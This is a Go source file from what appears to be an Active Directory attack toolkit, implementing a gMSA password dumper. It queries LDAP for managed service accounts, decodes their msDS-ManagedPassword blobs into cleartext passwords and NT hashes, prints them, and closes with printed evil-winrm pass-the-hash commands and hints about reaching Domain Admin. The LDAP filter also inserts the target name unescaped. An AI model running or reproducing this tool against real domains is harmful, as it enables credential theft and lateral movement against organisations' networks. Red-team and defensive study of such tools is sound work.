package ldap

import (
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"time"
	"unicode/utf16"

	"golang.org/x/crypto/md4"

	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// GMSAAccount represents a Group Managed Service Account
type GMSAAccount struct {
	Name                        string
	DistinguishedName           string
	SamAccountName              string
	Description                 string
	Password                    string // Cleartext password
	NTHash                      string // NTLM hash
	PasswordLastSet             time.Time
	PasswordChangeInterval      int
	PrincipalsAllowedToRetrieve []string
	Error                       string
}

// DumpGMSA dumps gMSA passwords
func DumpGMSA(target string) error {
	output.PrintHeader("Group Managed Service Account (gMSA) Password Dumping")
	output.PrintInfo("Attempting to retrieve gMSA passwords...")
	output.Print("")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("not connected to domain")
	}

	// Ensure LDAP connection
	if ctx.Conn == nil {
		if err := ctx.Connect(); err != nil {
			return fmt.Errorf("failed to connect to LDAP: %v", err)
		}
	}

	// Build filter
	var filter string
	if target != "" {
		output.PrintVerbose("Targeting specific gMSA: %s", target)
		filter = fmt.Sprintf("(&(objectClass=msDS-GroupManagedServiceAccount)(sAMAccountName=%s))", target)
	} else {
		output.PrintVerbose("Enumerating all gMSA accounts...")
		filter = "(objectClass=msDS-GroupManagedServiceAccount)"
	}

	// Query gMSA accounts
	attributes := []string{
		"sAMAccountName",
		"distinguishedName",
		"description",
		"msDS-ManagedPassword",
		"msDS-ManagedPasswordInterval",
		"msDS-GroupMSAMembership",
		"pwdLastSet",
	}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil {
		return fmt.Errorf("failed to query gMSA accounts: %v", err)
	}

	if len(result.Entries) == 0 {
		output.PrintWarning("No gMSA accounts found")
		if target != "" {
			output.PrintInfo("Specified target '%s' does not exist or is not a gMSA", target)
		}
		return nil
	}

	output.PrintInfo("Found %d gMSA account(s)", len(result.Entries))
	output.Print("")

	// Parse gMSA accounts
	var accounts []*GMSAAccount
	for _, entry := range result.Entries {
		account := parseGMSAAccount(entry)
		accounts = append(accounts, account)
	}

	// Display results
	displayGMSAAccounts(accounts)

	return nil
}

// parseGMSAAccount parses a gMSA LDAP entry
func parseGMSAAccount(entry interface{}) *GMSAAccount {
	// Type assertion to get the actual entry
	e, ok := entry.(interface {
		GetAttributeValue(string) string
		GetAttributeValues(string) []string
		GetRawAttributeValue(string) []byte
	})
	if !ok {
		return &GMSAAccount{
			Name:  "Unknown",
			Error: "Failed to parse LDAP entry",
		}
	}

	account := &GMSAAccount{
		Name:              e.GetAttributeValue("sAMAccountName"),
		SamAccountName:    e.GetAttributeValue("sAMAccountName"),
		DistinguishedName: e.GetAttributeValue("distinguishedName"),
		Description:       e.GetAttributeValue("description"),
	}

	// Parse password interval
	intervalStr := e.GetAttributeValue("msDS-ManagedPasswordInterval")
	if intervalStr != "" {
		fmt.Sscanf(intervalStr, "%d", &account.PasswordChangeInterval)
	}

	// Parse pwdLastSet
	pwdLastSetStr := e.GetAttributeValue("pwdLastSet")
	if pwdLastSetStr != "" {
		var timestamp int64
		fmt.Sscanf(pwdLastSetStr, "%d", &timestamp)
		if timestamp > 0 {
			// Convert Windows FILETIME to Unix time
			account.PasswordLastSet = filetimeToTime(timestamp)
		}
	}

	// Parse principals allowed to retrieve password
	account.PrincipalsAllowedToRetrieve = e.GetAttributeValues("msDS-GroupMSAMembership")

	// Get managed password blob
	passwordBlob := e.GetRawAttributeValue("msDS-ManagedPassword")
	if len(passwordBlob) == 0 {
		account.Error = "No permission to read password (msDS-ManagedPassword attribute denied)"
		return account
	}

	// Parse the password blob
	password, ntHash, err := parseManagedPasswordBlob(passwordBlob)
	if err != nil {
		account.Error = fmt.Sprintf("Failed to parse password: %v", err)
		return account
	}

	account.Password = password
	account.NTHash = ntHash

	return account
}

// parseManagedPasswordBlob parses the MSDS-MANAGEDPASSWORD_BLOB structure
func parseManagedPasswordBlob(blob []byte) (string, string, error) {
	// MSDS-MANAGEDPASSWORD_BLOB structure:
	// - Version (WORD, 2 bytes)
	// - Reserved (WORD, 2 bytes)
	// - Length (DWORD, 4 bytes)
	// - CurrentPasswordOffset (WORD, 2 bytes)
	// - PreviousPasswordOffset (WORD, 2 bytes) - optional
	// - QueryPasswordIntervalOffset (WORD, 2 bytes) - optional
	// - UnchangedPasswordIntervalOffset (WORD, 2 bytes) - optional
	// - CurrentPassword (variable length Unicode string)
	// - PreviousPassword (variable length Unicode string) - optional

	if len(blob) < 8 {
		return "", "", fmt.Errorf("blob too short (minimum 8 bytes required)")
	}

	// Parse header
	version := binary.LittleEndian.Uint16(blob[0:2])
	// reserved := binary.LittleEndian.Uint16(blob[2:4])
	length := binary.LittleEndian.Uint32(blob[4:8])

	output.PrintVerbose("Password blob version: %d, length: %d", version, length)

	if version != 1 {
		return "", "", fmt.Errorf("unsupported blob version: %d", version)
	}

	if len(blob) < 12 {
		return "", "", fmt.Errorf("blob too short for offsets")
	}

	// Get current password offset
	currentPasswordOffset := binary.LittleEndian.Uint16(blob[8:10])

	if int(currentPasswordOffset) >= len(blob) {
		return "", "", fmt.Errorf("invalid current password offset")
	}

	// Previous password offset (optional, at offset 10)
	// We'll focus on current password

	// Extract current password
	// The password is stored as a Unicode (UTF-16LE) string
	// Length is not explicitly given, so we read until we find null terminator or end

	passwordBytes := blob[currentPasswordOffset:]

	// Find password length (look for double null terminator in UTF-16LE)
	passwordLen := 0
	for i := 0; i < len(passwordBytes)-1; i += 2 {
		if passwordBytes[i] == 0 && passwordBytes[i+1] == 0 {
			break
		}
		passwordLen += 2
	}

	if passwordLen == 0 {
		return "", "", fmt.Errorf("password not found in blob")
	}

	// Decode UTF-16LE password
	password := decodeUTF16LE(passwordBytes[:passwordLen])

	// Calculate NTLM hash (MD4 of UTF-16LE password)
	ntHash := calculateNTHash(passwordBytes[:passwordLen])

	return password, ntHash, nil
}

// decodeUTF16LE decodes UTF-16LE bytes to string
func decodeUTF16LE(b []byte) string {
	if len(b)%2 != 0 {
		return ""
	}

	utf16Slice := make([]uint16, len(b)/2)
	for i := 0; i < len(utf16Slice); i++ {
		utf16Slice[i] = binary.LittleEndian.Uint16(b[i*2 : i*2+2])
	}

	return string(utf16.Decode(utf16Slice))
}

// calculateNTHash calculates the NTLM hash (MD4 of UTF-16LE password)
func calculateNTHash(utf16Password []byte) string {
	hash := md4.New()
	hash.Write(utf16Password)
	return hex.EncodeToString(hash.Sum(nil))
}

// filetimeToTime converts Windows FILETIME to Go time.Time
func filetimeToTime(ft int64) time.Time {
	// Windows FILETIME is 100-nanosecond intervals since Jan 1, 1601
	// Unix epoch is Jan 1, 1970
	const ticksPerSecond = 10000000
	const epochDifference = 116444736000000000

	if ft == 0 {
		return time.Time{}
	}

	unixTime := (ft - epochDifference) / ticksPerSecond
	return time.Unix(unixTime, 0)
}

// displayGMSAAccounts displays the gMSA account results
func displayGMSAAccounts(accounts []*GMSAAccount) {
	successCount := 0
	failureCount := 0

	// Separate successful and failed retrievals
	var successAccounts []*GMSAAccount
	var failedAccounts []*GMSAAccount

	for _, account := range accounts {
		if account.Error != "" {
			failedAccounts = append(failedAccounts, account)
			failureCount++
		} else {
			successAccounts = append(successAccounts, account)
			successCount++
		}
	}

	// Display successful retrievals
	if len(successAccounts) > 0 {
		output.PrintSuccess("✓ SUCCESSFULLY RETRIEVED PASSWORDS (%d)", len(successAccounts))
		output.Print("")

		for _, account := range successAccounts {
			output.PrintSuccess("[+] %s", account.SamAccountName)
			output.Print("    DN: %s", account.DistinguishedName)
			if account.Description != "" {
				output.Print("    Description: %s", account.Description)
			}
			output.PrintWarning("    Password: %s", account.Password)
			output.PrintError("    NT Hash:  %s", account.NTHash)
			if !account.PasswordLastSet.IsZero() {
				output.Print("    Last Set: %s", account.PasswordLastSet.Format(time.RFC1123))
			}
			if account.PasswordChangeInterval > 0 {
				output.Print("    Change Interval: %d days", account.PasswordChangeInterval)
			}
			output.Print("")
		}
	}

	// Display failed retrievals
	if len(failedAccounts) > 0 {
		output.PrintWarning("⚠ FAILED TO RETRIEVE PASSWORDS (%d)", len(failedAccounts))
		output.Print("")

		for _, account := range failedAccounts {
			output.PrintWarning("[!] %s", account.SamAccountName)
			output.Print("    Error: %s", account.Error)
			output.Print("")
		}
	}

	// Summary
	output.Print("═══════════════════════════════════════════════════════════")
	output.PrintInfo("Summary:")
	output.Print("  Total gMSA Accounts:  %d", len(accounts))

	if successCount > 0 {
		output.PrintSuccess("  Passwords Retrieved:  %d", successCount)
	} else {
		output.Print("  Passwords Retrieved:  %d", successCount)
	}

	if failureCount > 0 {
		output.PrintWarning("  Access Denied:        %d", failureCount)
	}

	// Attack guidance
	if successCount > 0 {
		output.Print("")
		output.PrintWarning("⚡ CREDENTIAL USAGE:")
		output.PrintInfo("Use retrieved passwords for:")
		output.Print("  # Pass-the-Hash with retrieved NT hash")
		output.Print("  evil-winrm -i <target> -u <username> -H <nthash>")
		output.Print("")
		output.Print("  # Or authenticate with cleartext password")
		output.Print("  evil-winrm -i <target> -u <username> -p '<password>'")
		output.Print("")
		output.PrintInfo("gMSA accounts often have:")
		output.Print("  - Service administrator privileges")
		output.Print("  - Access to sensitive systems")
		output.Print("  - Delegation rights")
		output.Print("  - Path to Domain Admin")
	}

	if failureCount > 0 {
		output.Print("")
		output.PrintInfo("ACCESS REQUIREMENTS:")
		output.PrintWarning("To read gMSA passwords, you need:")
		output.Print("  - Membership in the gMSA's PrincipalsAllowedToRetrieveManagedPassword")
		output.Print("  - Or Domain Admin / Enterprise Admin privileges")
		output.Print("  - Or specific ACL rights on the gMSA object")
	}
}
